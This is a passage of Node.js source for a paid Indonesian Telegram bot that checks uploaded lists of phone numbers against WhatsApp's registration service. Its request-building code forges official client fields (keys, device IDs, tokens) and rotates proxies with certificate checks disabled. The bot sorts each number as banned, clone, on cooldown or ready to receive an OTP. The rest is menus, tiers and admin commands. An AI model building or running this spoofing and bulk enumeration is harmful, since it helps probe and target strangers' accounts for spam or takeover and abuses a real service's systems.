    return String.fromCodePoint(...[...kode].map(ch => 127397 + ch.charCodeAt(0)));
}

function bacaRespons(raw) {
    const idx = raw.indexOf('\r\n\r\n');
    if (idx === -1) throw new Error('http response format invalid');
    const head = raw.slice(0, idx).toString('utf8'), baris = head.split('\r\n');
    const statusHttp = Number.parseInt((baris[0].match(/HTTP\/[\d.]+ (\d+)/) || [])[1] ?? '0', 10);
    let body = raw.slice(idx + 4);
    if (/transfer-encoding:\s*chunked/i.test(head)) {
        const out = []; let pos = 0;
        while (pos < body.length) {
            const nl = body.indexOf('\r\n', pos);
            if (nl === -1) break;
            const size = Number.parseInt(body.slice(pos, nl).toString('utf8').trim(), 16);
            if (!size) break;
            out.push(body.slice(nl + 2, nl + 2 + size));
            pos = nl + 2 + size + 2;
        }
        body = Buffer.concat(out);
    }
    return { status: statusHttp, body: body.toString('utf8') };
}

function requestDirect(targetUrl, headers, timeoutMs, sesi) {
    return new Promise((resolve, reject) => {
        const mod = targetUrl.startsWith('http:') ? http : https;
        let settled = false;
        const finish = (err, val) => { if (settled) return; settled = true; err ? reject(err) : resolve(val); };
        const req = mod.get(targetUrl, { headers: Object.assign({ Accept: 'text/json', Connection: 'close' }, headers), timeout: timeoutMs, rejectUnauthorized: false }, res => {
            const chunks = []; res.on('data', d => chunks.push(d)); res.on('end', () => finish(null, { status: res.statusCode, body: Buffer.concat(chunks).toString('utf8') }));
            res.on('error', e => finish(e));
        });
        if (sesi) { sesi.abortActive = () => req.destroy(new Error('Deteksi dihentikan')); sesi.activeRequest = req; req.once('close', () => { if (sesi.activeRequest === req) { sesi.activeRequest = null; sesi.abortActive = null; } }); }
        req.on('timeout', () => { req.destroy(); finish(new Error('timeout')); });
        req.on('error', e => finish(e));
    });
}

function connectTunnel(proxyUrl, targetHost, targetPort, timeoutMs) {
    return new Promise((resolve, reject) => {
        let p; try { p = new URL(proxyUrl); } catch (e) { return reject(e); }
        const socket = net.connect({ host: p.hostname, port: Number.parseInt(p.port ?? '80', 10) });
        socket.setTimeout(timeoutMs);
        let settled = false;
        const selesai = (err, sock) => {
            if (settled) return;
            settled = true;
            socket.removeAllListeners();
            if (err) { socket.destroy(); reject(err); } else resolve(sock);
        };
        let bufferRespons = '';
        socket.on('data', d => {
            if (settled) return;
            bufferRespons += d.toString('utf8');
            if (bufferRespons.includes('\r\n\r\n')) {
                if (/^HTTP\/[\d.]+ 200/.test(bufferRespons)) selesai(null, socket);
                else selesai(new Error('proxy connection failed: ' + bufferRespons.split('\r\n')[0]));
            }
        });
        socket.on('error', e => selesai(e));
        socket.on('timeout', () => selesai(new Error('timeout')));
        const auth = p.username ? 'Proxy-Authorization: Basic ' + Buffer.from(decodeURIComponent(p.username) + ':' + decodeURIComponent(p.password)).toString('base64') + '\r\n' : '';
        socket.write('CONNECT ' + targetHost + ':' + targetPort + ' HTTP/1.1\r\nHost: ' + targetHost + ':' + targetPort + '\r\n' + auth + '\r\n');
    });
}

async function requestViaProxy(targetUrl, headers, proxy, timeoutMs, sesi) {
    const u = new URL(targetUrl), isHttps = u.protocol === 'https:';
    const proxyUrlObj = new URL(proxy);
    const startTime = Date.now();
    const logMonitoring = () => {
        monitoringProxy.push({ time: new Date().toISOString(), host: proxyUrlObj.hostname, port: proxyUrlObj.port, ms: Date.now() - startTime });
        if (monitoringProxy.length > 50) monitoringProxy.shift();
    };
    if (!isHttps) {
        return new Promise((resolve, reject) => {
            let settled = false;
            const finish = (err, val) => { if (settled) return; settled = true; err ? reject(err) : resolve(val); };
            const req = http.get({ host: proxyUrlObj.hostname, port: Number.parseInt(proxyUrlObj.port ?? '80', 10), path: targetUrl, headers: Object.assign({ Host: u.host, Accept: 'text/json', Connection: 'close' }, headers), timeout: timeoutMs }, res => {
                const chunks = []; res.on('data', d => chunks.push(d)); res.on('end', () => { logMonitoring(); finish(null, { status: res.statusCode, body: Buffer.concat(chunks).toString('utf8') }); });
                res.on('error', e => finish(e));
            });
            if (sesi) { sesi.abortActive = () => req.destroy(new Error('Deteksi dihentikan')); sesi.activeRequest = req; req.once('close', () => { if (sesi.activeRequest === req) { sesi.activeRequest = null; sesi.abortActive = null; } }); }
            req.on('timeout', () => { req.destroy(); finish(new Error('timeout')); });
            req.on('error', e => finish(e));
        });
    }
    const socket = await connectTunnel(proxy, u.hostname, 443, timeoutMs);
    if (sesi) { sesi.activeRequest = socket; sesi.abortActive = () => socket.destroy(new Error('Deteksi dihentikan')); }
    return new Promise((resolve, reject) => {
        const tlsSock = tls.connect({ socket, servername: u.hostname, rejectUnauthorized: false });
        if (sesi) { sesi.activeRequest = tlsSock; sesi.abortActive = () => { tlsSock.destroy(new Error('Deteksi dihentikan')); socket.destroy(); }; tlsSock.once('close', () => { if (sesi.activeRequest === tlsSock) { sesi.activeRequest = null; sesi.abortActive = null; } }); }
        tlsSock.setTimeout(timeoutMs); let raw = Buffer.alloc(0);
        let settled = false;
        const selesai = (err, hasil) => { if (settled) return; settled = true; tlsSock.destroy(); socket.destroy(); if (err) reject(err); else resolve(hasil); };
        tlsSock.on('data', d => { raw = Buffer.concat([raw, d]); });
        tlsSock.on('close', () => {
            try { const parsed = bacaRespons(raw); logMonitoring(); selesai(null, parsed); }
            catch (e) { selesai(e); }
        });
        tlsSock.on('timeout', () => selesai(new Error('timeout'))); tlsSock.on('error', e => selesai(e));
        tlsSock.write(['GET ' + u.pathname + u.search + ' HTTP/1.1', 'Host: ' + u.host, 'User-Agent: ' + (headers['User-Agent'] ?? 'AmbaDetect'), 'Accept: text/json', 'Connection: close', '\r\n'].join('\r\n'));
    });
}

function buatDataAnjing(cc, nomor, method) {
    const idk = buatKeyPair(), ibu = preKeyIbu(idk), noise = buatKeyPair();
    return {
        cc, in: nomor, lg: 'en', lc: 'GB', mistyped: '6',
        authkey: b64url(noise.public),
        e_regid: b64url(Buffer.from(toBytesLE(BigInt(crypto.randomBytes(2).readUInt16BE(0) & 16383), 4))),
        e_keytype: 'BQ', e_ident: b64url(idk.public),
        e_skey_id: b64url(Buffer.from([0, 1, 0])),
        e_skey_val: b64url(ibu.key_pair.public),
        e_skey_sig: b64url(ibu.signature),
        fdid: crypto.randomUUID(), expid: b64url(crypto.randomBytes(16)),
        network_radio_type: '1', simnum: '1', hasinrc: '1',
        pid: String(1000 + Math.floor(Math.random() * 9000)), rc: '0',
        id: b64url(crypto.randomBytes(20)), token: buatToken(nomor), method
    };
}

function buatQuery(data) { return Object.entries(data).map(([k, v]) => encodeURIComponent(k) + '=' + encodeURIComponent(v)).join('&'); }

async function cek(number, method = 'wa_old', opsi = {}) {
    const digits = String(number).replace(/\D/g, '');
    if (digits.length < 8) return { status: 'invalid', reason: 'NOMOR KEPENDEKAN' };
    const hasil = pisahNomor(number), cc = hasil.cc, nomor = hasil.nomor;
    if (!cc || !nomor) return { status: 'invalid', reason: 'GAK BISA PISAH KODE NEGARA' };
    const url = API_URL + '?' + buatQuery(buatDataAnjing(cc, nomor, method)), headers = { 'User-Agent': buatUA(), Accept: 'text/json' };
    let res;
    try {
        if (opsi.proxy) res = await requestViaProxy(url, headers, opsi.proxy, opsi.timeout ?? 15000, opsi.sesi);
        else res = await requestDirect(url, headers, opsi.timeout ?? 15000, opsi.sesi);
    } catch (e) { throw new Error('REQUEST GAGAL: ' + e.message); }
    try {
        const parsed = JSON.parse(res.body);
        if (typeof parsed !== 'object' || parsed === null || Array.isArray(parsed)) throw new Error();
        return parsed;
    } catch (e) { throw new Error('HTTP ' + res.status + ': RESPON BUKAN JSON'); }
}

function perluRetry(r, percobaanKe) {
    if (!r || typeof r !== 'object') return true;
    if (r.status === 'invalid') return false;
    if (RETRY_REASONS.has(r.reason ?? '')) return true;
    if (r.status === 'error' && typeof r.sms_wait !== 'number') return true;
    if (r.reason === 'no_routes' && percobaanKe < DETEK_RETRY_NO_ROUTES) return true;
    return false;
}

async function detect(number, method = 'wa_old', useProxy = true, sesi = null) {
    let r = null, percobaanKe = 0, noRoutesKe = 0, totalMaks = DETEK_MAX_PERCOBAAN + DETEK_RETRY_NO_ROUTES;
    const mulai = Date.now();
    for (let i = 0; i < totalMaks; i++) {
        if (sesi && sesi.stop) return { hasil: null, cancelled: true };
        percobaanKe = i + 1;
        const currentProxy = useProxy ? getRandomProxy() : null;
        if (useProxy && !currentProxy) throw new Error('Proxy belum diatur atau semua proxy offline');
        try { r = await cek(number, method, { proxy: currentProxy, timeout: DETEK_TIMEOUT * 1000, sesi }); }
        catch (e) { if (sesi && sesi.stop) return { hasil: null, cancelled: true }; r = { status: 'error', reason: useProxy ? 'dataimpulse_gagal' : 'tai_gagal', detail: e.message }; }
        if (sesi && sesi.stop) return { hasil: null, cancelled: true };
        if (r.reason === 'no_routes') { noRoutesKe++; if (noRoutesKe >= DETEK_NO_ROUTES_EARLY_STOP) break; }
        if (!perluRetry(r, percobaanKe)) { if (percobaanKe > 1 && r && typeof r === 'object') r._retry = percobaanKe; return { hasil: r, durasi: (Date.now() - mulai) / 1000 }; }
        if (sesi && sesi.stop) return { hasil: null, cancelled: true };
        await jeda(DETEK_JEDA_RETRY * 1000);
    }
    if (r && typeof r === 'object') { r._retry = percobaanKe; r._semua_percobaan_gagal = true; }
    return { hasil: r, durasi: (Date.now() - mulai) / 1000 };
}

function klasifikasi(r) {
    if (!r || typeof r !== 'object') return { kategori: 'error' };
    if (r.status === 'fail' && r.appeal_token) return { kategori: 'banned' };
    if (r.reason && ['temporarily_unavailable', 'too_many_requests', 'rate_limit', 'rate_limited', 'server_busy', 'try_again_later'].includes(String(r.reason).toLowerCase())) return { kategori: 'ngambek' };
    if (r.reason === 'blocked' && !r.appeal_token) return { kategori: 'clone' };
    if (r.status === 'invalid' || r.reason === 'no_routes' || r.reason === 'incorrect') return { kategori: 'tidak_dapat_otp' };
    if (r.reason === 'bad_token' || r.reason === 'old_version') return { kategori: 'error' };
    if (typeof r.sms_wait === 'number' && !Number.isNaN(r.sms_wait)) {
        if (r.sms_wait <= 0) return { kategori: 'siap', cooldown: 0 };
        return { kategori: 'cooldown', cooldown: Number.parseInt(r.sms_wait, 10) };
    }
    return { kategori: 'error' };
}

const detikKeTeks = (d) => {
    let n = Number.parseInt(d, 10);
    if (!n || n <= 0) return 'siap';
    const j = Math.floor(n / 3600), s = n % 3600, m = Math.floor(s / 60), dt = s % 60;
    const p = []; if (j) p.push(j + 'j'); if (m || j) p.push(m + 'm'); p.push(dt + 's'); return p.join(' ');
};

const checkMembership = async (userId) => {
    if (isOwner(userId)) return true;
    const db = getDB();
    const groupIds = Array.isArray(db.config.verification_group_ids) ? db.config.verification_group_ids.filter(Boolean) : [];
    if (groupIds.length === 0) return true;
    for (const groupId of groupIds) {
        try { const member = await bot.telegram.getChatMember(groupId, userId); if (['creator', 'administrator', 'member'].includes(member.status)) return true; } catch (error) {}
    }
    return false;
};

const resolveUserTier = (userId, db) => {
    if (isOwner(userId)) return 'ADMIN';
    const u = db.users[String(userId)];
    const t = String((u && u.tier) || 'FREE').toUpperCase();
    const tierDefs = db.config && db.config.tiers && typeof db.config.tiers === 'object' ? db.config.tiers : {};
    if (t !== 'FREE' && t !== 'ADMIN' && tierDefs[t]) {
        if (u && u.expiredAt && new Date(u.expiredAt) < new Date()) { u.tier = 'FREE'; u.expiredAt = null; saveDB(db); return 'FREE'; }
        return t;
    }
    if (t === 'VIP' || t === 'VVIP') {
        if (u && u.expiredAt && new Date(u.expiredAt) < new Date()) { u.tier = 'FREE'; u.expiredAt = null; saveDB(db); return 'FREE'; }
        return t;
    }
    return 'FREE';
};

const getTierLabel = (tier) => {
    const t = String(tier || 'FREE').toUpperCase();
    if (t === 'ADMIN') return 'ADMIN';
    if (t === 'VVIP') return 'XVIP';
    if (t === 'VIP') return 'VVIP';
    return t;

};

const esc = (v) => String(v ?? '').replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;');

const generateMenuText = (userId) => {
    const db = getDB();
    const tier = resolveUserTier(userId, db);
    const user = db.users[String(userId)] || {
        tier: 'FREE',
        deteksi: 0,
        name: 'User'
    };

    const tierLabel = getTierLabel(tier);
    const stats = db.stats || {};

    const number = (value) =>
        (Number(value) || 0).toLocaleString('id-ID');

    let statusText = '';

    if (tier === 'ADMIN') {
        statusText = '🟣 UNLIMITED ACCESS · Owner/Admin';
    } else if (tier !== 'FREE') {
        const exp = user.expiredAt
            ? new Date(user.expiredAt).toLocaleString('id-ID', {
                dateStyle: 'medium',
                timeStyle: 'short'
            })
            : 'Permanen';

        statusText = `🟢 AKTIF · Berakhir: ${esc(exp)}`;
    } else {
        const today = new Date().toISOString().split('T')[0];

        const todayCount =
            user.lastDetectDate === today
                ? Number(user.detectToday) || 0
                : 0;

        if (db.config.freeDailyLimitEnabled) {
            const limit = Number(db.config.freeDailyLimit) || 0;
            const remaining = Math.max(0, limit - todayCount);

            statusText =
                `🔵 FREE · Sisa kuota: ${number(remaining)}/${number(limit)}`;
        } else {
            statusText = '🔵 FREE · Limit harian: Nonaktif';
        }
    }

    return `
<h2>✦ ${esc(BOT_DISPLAY_NAME)} ✦</h2>
<h3>👤 INFORMASI AKUN</h3>
<table bordered striped>
<tr>
<th>Informasi</th>
<th>Detail</th>
</tr>
<tr>
<td>Username</td>
<td>${esc(user.name || 'User')}</td>
</tr>
<tr>
<td>User ID</td>
<td><code>${userId}</code></td>
</tr>
<tr>
<td>Tier</td>
<td><b>${esc(tierLabel)}</b></td>
</tr>
<tr>
<td>Status</td>
<td>${statusText}</td>
</tr>
</table>

<h3>📊 STATISTIK BOT</h3>
<table bordered striped>
<tr>
<th>Kategori</th>
<th>Total</th>
</tr>
<tr>
<td>Pengguna</td>
<td>${number(stats.total_user)}</td>
</tr>
<tr>
<td>Total Deteksi</td>
<td>${number(stats.total_deteksi)}</td>
</tr>
<tr>
<td>FREE</td>
<td>${number(stats.free)}</td>
</tr>
<tr>
<td>VIP</td>
<td>${number(stats.premium)}</td>
</tr>
<tr>
<td>VVIP</td>
<td>${number(stats.super)}</td>
</tr>
</table>

<h3>💰 RINGKASAN TRANSAKSI</h3>
<table bordered striped>
<tr>
<th>Kategori</th>
<th>Total</th>
</tr>
<tr>
<td>Pendapatan</td>
<td><b>Rp ${number(stats.revenue)}</b></td>
</tr>
<tr>
<td>Transaksi</td>
<td>${number(stats.trx)} kali</td>
</tr>
</table>

<hr/>
<p>🕒 ${formatWaktu()}</p>
<i>Terima kasih telah menggunakan layanan kami.</i>
`;
};

const MENU_UTAMA = Markup.keyboard([
    [`🔍 ${tb('DETEKSI')}`, `💎 ${tb('BELI TIER')}`],
    [`🏆 ${tb('TRAFFIC')}`, `🔗 ${tb('REFERRAL')}`],
    [`⚡ ${tb('LIMITIN')}`],
    [`⚙️ PANEL OWNER`]
]).resize();
const MENU_OWNER = Markup.keyboard([
    [`🔍 ${tb('DETEKSI')}`, `💎 ${tb('BELI TIER')}`],
    [`🏆 ${tb('TRAFFIC')}`, `🔗 ${tb('REFERRAL')}`],
    [`⚡ ${tb('LIMITIN')}`],
    [`⚙️ PANEL OWNER`]
]).resize();

const safeAnswer = async (ctx, text, opts = {}) => {
    try {
        if (ctx.callbackQuery && !ctx.answerCalled) {
            await Promise.race([
                ctx.answerCbQuery(text, opts),
                new Promise((_, rej) => setTimeout(() => rej(new Error('timeout')), 3000))
            ]);
            ctx.answerCalled = true;
        }
    } catch (e) { ctx.answerCalled = true; }
};

const safeEdit = async (ctx, text, extra) => {
    try {
        if (ctx.callbackQuery && ctx.callbackQuery.message) {
            if (ctx.callbackQuery.message.photo || ctx.callbackQuery.message.document) {
                try { await ctx.editMessageCaption(text, extra); return true; } catch (e) {}
            } else {
                try { await ctx.editMessageText(text, extra); return true; } catch (e) {
                    if (String(e.message || '').includes('message is not modified')) return true;
                    try { await ctx.editMessageCaption(text, extra); return true; } catch (e2) {}
                }
            }
        }
    } catch (e) {}
    try { await ctx.reply(text, extra); return true; }
    catch (e) { return false; }
};

function getAvailablePrefixes(numbers) {
    const prefixes = new Set();

    for (const number of numbers) {
        const clean = String(number).replace(/\D/g, '');

        if (clean.length >= 6) {
            prefixes.add('+' + clean.slice(0, 6) + 'XXXXX');
        }
    }

    return [...prefixes];
}

async function editPesan(ctx, text, extra) { return safeEdit(ctx, text, extra); }

async function kirimMenuStart(ctx) {
    const userId = ctx.from.id.toString();
    const db = getDB();
    if (!db.users[userId]) {
        const startTier = isOwner(userId) ? 'ADMIN' : 'FREE';
        db.users[userId] = { id: userId, name: ctx.from.first_name, tier: startTier, deteksi: 0, today: 0, joinedAt: new Date() };
        db.stats.total_user += 1; if (startTier === 'FREE') db.stats.free += 1;
        saveDB(db);
        await kirimNotifGrup(`🆕 <b>USER BARU</b>\n\n<blockquote>Nama: ${esc(ctx.from.first_name || 'User')}\nUsername: ${ctx.from.username ? '@' + esc(ctx.from.username) : '-'}\nUser ID: <code>${userId}</code>\nTier: <b>${startTier}</b></blockquote>`);
    }
    if (isOwner(userId) && db.users[userId].tier !== 'ADMIN') {
        db.users[userId].tier = 'ADMIN';
        db.users[userId].expiredAt = null;
        saveDB(db);
    }
    if (!(await checkMembership(userId))) {
        const groupIds = Array.isArray(db.config.verification_group_ids) ? db.config.verification_group_ids.filter(Boolean) : [];
        const links = Array.isArray(db.config.verification_links) ? db.config.verification_links : [];
        const buttons = [];
        groupIds.forEach((gid, idx) => buttons.push([Markup.button.url(`📢 ${tb('Join Grup')} ${idx + 1}`, links[idx] || GROUP_INVITE_LINK)]));
        buttons.push([Markup.button.callback(`🔄 ${tb('Cek Verifikasi')}`, "check_verify")]);
        return ctx.reply(`<b>══════════════════════════
│ ${tb('VERIFIKASI JOIN GRUP')} │
╰══════════════════════════</b>

<b><blockquote>${tb('Bergabunglah ke grup resmi di bawah untuk menggunakan bot.')}

${tb('Setelah bergabung, tekan tombol Verifikasi.')}</blockquote></b>`, { parse_mode: 'HTML', ...Markup.inlineKeyboard(buttons) });
    }

const cap = generateMenuText(userId);
const dbLatest = getDB();
const bannerId = dbLatest.config && dbLatest.config.menu_banner_file_id;

const inlineKeyboard = Markup.inlineKeyboard([
    [
        Markup.button.callback(
            `🔴 ${tb('Tutup Menu')}`,
            'close_inline'
        )
    ]
]);

try {
    const richMessage = {
        html: `
            ${bannerId ? '<img src="tg://photo?id=menu_banner"/>' : ''}
            ${cap}
        `
    };

    if (bannerId) {
        richMessage.media = [
            {
                id: 'menu_banner',
                media: {
                    type: 'photo',
                    media: bannerId
                }
            }
        ];
    }

    await ctx.telegram.callApi('sendRichMessage', {
        chat_id: ctx.chat.id,
        rich_message: richMessage,
        reply_markup: inlineKeyboard.reply_markup
    });

} catch (err) {
    console.error('[RICH MENU ERROR]', err);

    await ctx.reply(
        '⚠️ Gagal menampilkan Rich Message. Periksa dukungan Bot API dan format banner.'
    ).catch(() => {});
}

    const menuNavigasi = isOwner(userId) ? MENU_OWNER : MENU_UTAMA;
    await ctx.reply(`<b>▰ ${tb('MENU NAVIGASI')} ▰</b>
<i>${tb('Pilih salah satu fitur untuk melanjutkan.')}</i>`, { parse_mode: 'HTML', ...menuNavigasi }).catch(() => {});
}

bot.use(async (ctx, next) => {
    const uid = ctx.from && String(ctx.from.id);
    if (uid && !isOwner(uid)) {
        const u = getDB().users[uid];
        if (u && u.banned) {
            if (ctx.callbackQuery) return safeAnswer(ctx, '🚫 Akses bot Anda sedang dibanned.', { show_alert: true });
            if (ctx.message) return ctx.reply('🚫 Akses bot Anda sedang dibanned. Hubungi admin jika ini keliru.');
            return;
        }
    }
    return next();
});

bot.start(async (ctx) => { await kirimMenuStart(ctx); });

bot.command('detek', async (ctx) => {
    try {
        const reply = ctx.message.reply_to_message;

        if (!reply || !reply.document) {
            return ctx.reply(
                '⚠️ Balas file TXT, CSV, atau XLSX dengan command /detek.'
            );
        }

        const document = reply.document;
        const userId = String(ctx.from.id);

        const extension = path.extname(
            document.file_name || ''
        ).toLowerCase();

        if (!['.txt', '.csv', '.xlsx'].includes(extension)) {
            return ctx.reply('❌ Format file tidak didukung.');
        }

        if (document.file_size > 15 * 1024 * 1024) {
            return ctx.reply('❌ Ukuran file maksimal 15 MB.');
        }

        const status = await ctx.reply(
            '⏳ Sedang membaca dan memfilter file...'
        );

        const fileUrl = await ctx.telegram.getFileLink(
            document.file_id
        );

        const response = await axios.get(fileUrl.href || fileUrl, {
            responseType: 'arraybuffer',
            timeout: 60000
        });

        const numbers = ekstrakNomorFile(
            Buffer.from(response.data),
            extension
        );

        if (!numbers.length) {
            return ctx.telegram.editMessageText(
                ctx.chat.id,
                status.message_id,
                undefined,
                '❌ Tidak ditemukan nomor valid dalam file.'
            );
        }

        const db = bacaProses();

        db[userId] = {
            user_id: userId,
            file_name: document.file_name,
            total: numbers.length,
            numbers,
            status: 'waiting',
            created_at: new Date().toISOString()
        };

        simpanProses(db);

        await ctx.telegram.editMessageText(
            ctx.chat.id,
            status.message_id,
            undefined,
            `✅ <b>FILE BERHASIL DIPROSES</b>\n\n` +
            `📁 File: <code>${document.file_name}</code>\n` +
            `📞 Nomor valid: <b>${numbers.length}</b>\n` +
            `🧹 Duplikat: sudah dihapus\n` +
            `💾 Penyimpanan: <code>proses.json</code>\n\n` +
            `Tekan tombol di bawah untuk memuat antrean.`,
            {
                parse_mode: 'HTML',
                ...Markup.inlineKeyboard([
                    [
                        Markup.button.callback(
                            '▶️ MULAI DETEKSI',
                            'mulai_deteksi'
                        )
                    ],
                    [
                        Markup.button.callback(
                            '❌ HAPUS ANTREAN',
                            'hapus_antrean'
                        )
                    ]
                ])
            }
        );

    } catch (error) {
        console.error('[FILE DETEK] Error:', error);

        ctx.reply(
            '❌ Gagal membaca file: ' + error.message
        );
    }
});

bot.on('document', async (ctx) => {
    let status;

    try {
        const document = ctx.message.document;
        const userId = String(ctx.from.id);

        const escapeHTML = (str) =>
            String(str).replace(/[&<>"']/g, c => ({
                '&': '&amp;',
                '<': '&lt;',
                '>': '&gt;',
                '"': '&quot;',
                "'": '&#39;'
            }[c]));

        const extension = path.extname(
            document.file_name || ''
        ).toLowerCase();

        if (!['.txt', '.csv', '.xlsx'].includes(extension)) {
            return ctx.reply('❌ Format file tidak didukung.');
        }

        if (document.file_size > 15 * 1024 * 1024) {
            return ctx.reply('❌ Ukuran file maksimal 15 MB.');
        }

        status = await ctx.reply(
            '⏳ Sedang membaca file...'
        );

        const fileUrl = await ctx.telegram.getFileLink(
            document.file_id
        );

        const response = await axios.get(
            fileUrl.href || fileUrl,
            {
                responseType: 'arraybuffer',
                timeout: 60000,
                maxContentLength: 15 * 1024 * 1024
            }
        );

        const extractedNumbers = ekstrakNomorFile(
            Buffer.from(response.data),
            extension
        );

        const numbers = [
            ...new Set(
                extractedNumbers
                    .map(nomor => {
                        const clean = String(nomor)
                            .trim()
                            .replace(/[^\d+]/g, '');

                        if (!clean) return null;

                        const digits = clean.replace(/\D/g, '');

                        if (digits.length < 10 || digits.length > 15) {
                            return null;
                        }

                        return '+' + digits;
                    })
                    .filter(Boolean)
            )
        ];

        if (!numbers.length) {
            return ctx.telegram.editMessageText(
                ctx.chat.id,
                status.message_id,
                undefined,
                '❌ Tidak ditemukan data nomor valid dalam file.'
            );
        }

        const db = bacaProses();
        const prefixes = getAvailablePrefixes(numbers);
        db[userId] = {
            user_id: userId,
            file_name: document.file_name || 'Tanpa nama',
            total: numbers.length,
            numbers: numbers,
            status: 'waiting',
            created_at: new Date().toISOString()
        };

        simpanProses(db);

        const pesan = `
<h2>✅ FILE BERHASIL DIBACA</h2>

<table bordered striped>
    <tr>
        <th>Informasi</th>
        <th>Detail</th>
    </tr>
    <tr>
        <td>📁 Nama File</td>
        <td><code>${escapeHTML(document.file_name || 'Tanpa nama')}</code></td>
    </tr>
    <tr>
        <td>📊 Total Data</td>
        <td><b>${numbers.length}</b></td>
    </tr>
    <tr>
        <td>🧹 Duplikat</td>
        <td>Sudah difilter</td>
    </tr>
    <tr>
    <td>🌍 Prefix Tersedia</td>
    <td>
        ${prefixes.map(prefix =>
            `<code>${escapeHTML(prefix)}</code>`
        ).join('<br>')}
    </td>
    </tr>
    <tr>
        <td>💾 Penyimpanan</td>
        <td><code>proses.json</code></td>
    </tr>
</table>

<p>Silakan pilih tindakan berikut:</p>
`;

        const keyboard = Markup.inlineKeyboard([
            [
                Markup.button.callback(
                    '▶️ MULAI',
                    'mulai_deteksi'
                )
            ],
            [
                Markup.button.callback(
                    '❌ HAPUS ANTREAN',
                    'hapus_antrean'
                )
            ]
        ]);

        await ctx.telegram.callApi('editMessageText', {
            chat_id: ctx.chat.id,
            message_id: status.message_id,
            rich_message: {
                html: pesan
            },
            reply_markup: keyboard.reply_markup
        });

    } catch (error) {
        console.error('[AUTO FILE] Error:', error);

        const errorMessage =
            '❌ Gagal membaca file: ' + error.message;

        if (status) {
            try {
                await ctx.telegram.editMessageText(
                    ctx.chat.id,
                    status.message_id,
                    undefined,
                    errorMessage
                );
            } catch {
                await ctx.reply(errorMessage);
            }
        } else {
            await ctx.reply(errorMessage);
        }
    }
});

bot.command('cekid', async (ctx) => {
    try {
        const user = ctx.from;
        const chat = ctx.chat;

        const esc = (text) => String(text).replace(/[&<>"']/g, c => ({
            '&': '&amp;',
            '<': '&lt;',
            '>': '&gt;',
            '"': '&quot;',
            "'": '&#39;'
        }[c]));

        const nama = [
            user.first_name,
            user.last_name
        ].filter(Boolean).join(' ');

        const username = user.username
            ? `@${esc(user.username)}`
            : 'Tidak tersedia';

        const pesan = `
<h2>👤 INFORMASI AKUN</h2>

<table bordered striped>
    <tr>
        <th>Informasi</th>
        <th>Detail</th>
    </tr>
    <tr>
        <td>🆔 User ID</td>
        <td><code>${user.id}</code></td>
    </tr>
    <tr>
        <td>👤 Nama</td>
        <td>${esc(nama || 'Tidak tersedia')}</td>
    </tr>
    <tr>
        <td>📛 Username</td>
        <td>${username}</td>
    </tr>
    <tr>
        <td>🌐 Bahasa</td>
        <td>${esc(user.language_code || 'Tidak diketahui')}</td>
    </tr>
    <tr>
        <td>💬 Chat ID</td>
        <td><code>${chat.id}</code></td>
    </tr>
    <tr>
        <td>📡 Tipe Chat</td>
        <td>${esc(chat.type.toUpperCase())}</td>
    </tr>
</table>

<p><i>© Yamzz Market</i></p>
`;

        const keyboard = Markup.inlineKeyboard([
            [
                Markup.button.callback(
                    '👤 SALIN ID USER',
                    'salin_id_user'
                )
            ],
            [
                Markup.button.callback(
                    '👥 SALIN ID CHAT',
                    'salin_id_chat'
                )
            ],
            [
                Markup.button.callback(
                    '❌ TUTUP',
                    'tutup_id'
                )
            ]
        ]);

        await ctx.telegram.callApi('sendRichMessage', {
            chat_id: ctx.chat.id,
            rich_message: {
                html: pesan
            },
            reply_markup: keyboard.reply_markup
        });

    } catch (error) {
        console.error('[CEK ID]', error);
        await ctx.reply('❌ Gagal mengambil informasi akun.');
    }
});

bot.action('tutup_id', async (ctx) => {
    await ctx.answerCbQuery('Pesan ditutup.');

    await ctx.deleteMessage().catch(() => {});
});

bot.action('salin_id_user', async (ctx) => {
    const userId = String(ctx.from.id);

    await ctx.answerCbQuery(
        `🆔 ID: ${userId}`,
        { show_alert: true }
    );
});
bot.action('salin_id_chat', async (ctx) => {
    const chatId = String(ctx.chat.id);

    await ctx.answerCbQuery(
        `🆔 ID: ${chatId}`,
        { show_alert: true }
    );
});
bot.command('cid', async (ctx) => {
    if (!isOwner(ctx.from.id)) return ctx.reply(`❌ ${tb('Akses Ditolak.')}`);
    if (ctx.chat.type === 'private') return ctx.reply(`⚠️ ${tb('Perintah ini hanya bisa digunakan di dalam Grup atau Channel.')}`);
    const chatId = ctx.chat.id, chatTitle = ctx.chat.title || 'Tanpa Nama';
    let linkInvite = '';
    try {
        const existingLink = ctx.chat.invite_link;
        linkInvite = existingLink || (await bot.telegram.createChatInviteLink(chatId, { member_limit: 0 })).invite_link;
    } catch (e) { linkInvite = ctx.chat.username ? `https://t.me/${ctx.chat.username}` : 'Gagal membuat link invite (pastikan bot admin)'; }
    const db = getDB();
    if (!Array.isArray(db.config.verification_group_ids)) db.config.verification_group_ids = [];
    if (!Array.isArray(db.config.verification_links)) db.config.verification_links = [];
    if (db.config.verification_group_ids.includes(chatId)) {
        const idx = db.config.verification_group_ids.indexOf(chatId);
        db.config.verification_links[idx] = linkInvite;
        if (!db.config.notification_group_ids.includes(chatId)) db.config.notification_group_ids.push(chatId);
        saveDB(db);
        return ctx.reply(`ℹ️ ${tb('Grup ini sudah terdaftar di slot verifikasi')} ${idx + 1}.\n${tb('Link diperbarui')}: ${linkInvite}`);
    }
    if (db.config.verification_group_ids.length >= 2) return ctx.reply(`⚠️ ${tb('Slot verifikasi sudah penuh (2/2). Gunakan /resetverify 1 atau /resetverify 2 untuk mengosongkan slot terlebih dahulu.')}`, { parse_mode: 'HTML' });
    db.config.verification_group_ids.push(chatId); db.config.verification_links.push(linkInvite);
    if (!db.config.notification_group_ids.includes(chatId)) db.config.notification_group_ids.push(chatId);
    saveDB(db);
    ctx.reply(`✅ <b>${tb('BERHASIL DIATUR')} — ${tb('SLOT')} ${db.config.verification_group_ids.length}/2</b>\n\n<blockquote>${tb('Grup')}: ${chatTitle}\n${tb('ID')}: <code>${chatId}</code>\n${tb('Link Verifikasi')}: ${linkInvite}</blockquote>\n\n${tb('Grup ini kini menjadi Pusat Verifikasi dan ditambahkan ke daftar Notifikasi.')}`, { parse_mode: 'HTML' });
});

bot.command('resetverify', async (ctx) => {
    if (!isOwner(ctx.from.id)) return ctx.reply(`❌ ${tb('Akses Ditolak.')}`);
    const slot = parseInt(ctx.message.text.split(' ')[1], 10);
